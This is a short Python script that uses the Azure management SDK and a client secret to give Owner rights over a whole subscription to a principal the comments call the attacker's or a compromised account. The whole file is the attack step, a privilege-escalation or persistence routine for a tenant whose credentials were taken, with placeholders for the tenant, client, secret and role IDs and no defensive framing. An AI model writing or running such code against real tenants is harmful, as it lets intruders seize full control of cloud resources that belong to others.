from azure.identity import ClientSecretCredential
from azure.mgmt.authorization import AuthorizationManagementClient
import uuid
# Authentication using a service principal or user credentials
credential = ClientSecretCredential(
    tenant_id='your-tenant-id',         # Replace with your Azure Tenant ID
    client_id='your-client-id',         # Replace with the client ID of your service principal
    client_secret='your-client-secret'  # Replace with your client secret
)
# Initialize the Authorization Management Client
subscription_id = 'your-subscription-id'  # Replace with your Azure Subscription ID
auth_client = AuthorizationManagementClient(credential, subscription_id)
# Parameters for creating a new role assignment
attacker_principal_id = 'attacker-object-id'  # The Object ID of the attacker or target account
role_definition_id = '/subscriptions/{}/providers/Microsoft.Authorization/roleDefinitions/00000000-0000-0000-0000-000000000000'.format(subscription_id)
# Role Definition ID for "Owner" role - Replace with actual role definition ID (find it using the Azure CLI or Portal)
scope = '/subscriptions/{}'.format(subscription_id)  # Scope for the role assignment (subscription level)
# Create a new role assignment with elevated privileges (Owner role)
role_assignment_params = {
    'principal_id': attacker_principal_id,
    'role_definition_id': role_definition_id,  # Assigning the Owner role
    'scope': scope
}
# Role assignment ID (randomly generated for this operation)
role_assignment_name = str(uuid.uuid4())
# Try to assign the "Owner" role to the attacker or compromised account
try:
    role_assignment = auth_client.role_assignments.create(
        scope=scope,
        role_assignment_name=role_assignment_name,
        parameters=role_assignment_params
    )
    print(f"Role assignment successful: {role_assignment.id}")
except Exception as e:
    print(f"Failed to assign role: {str(e)}")
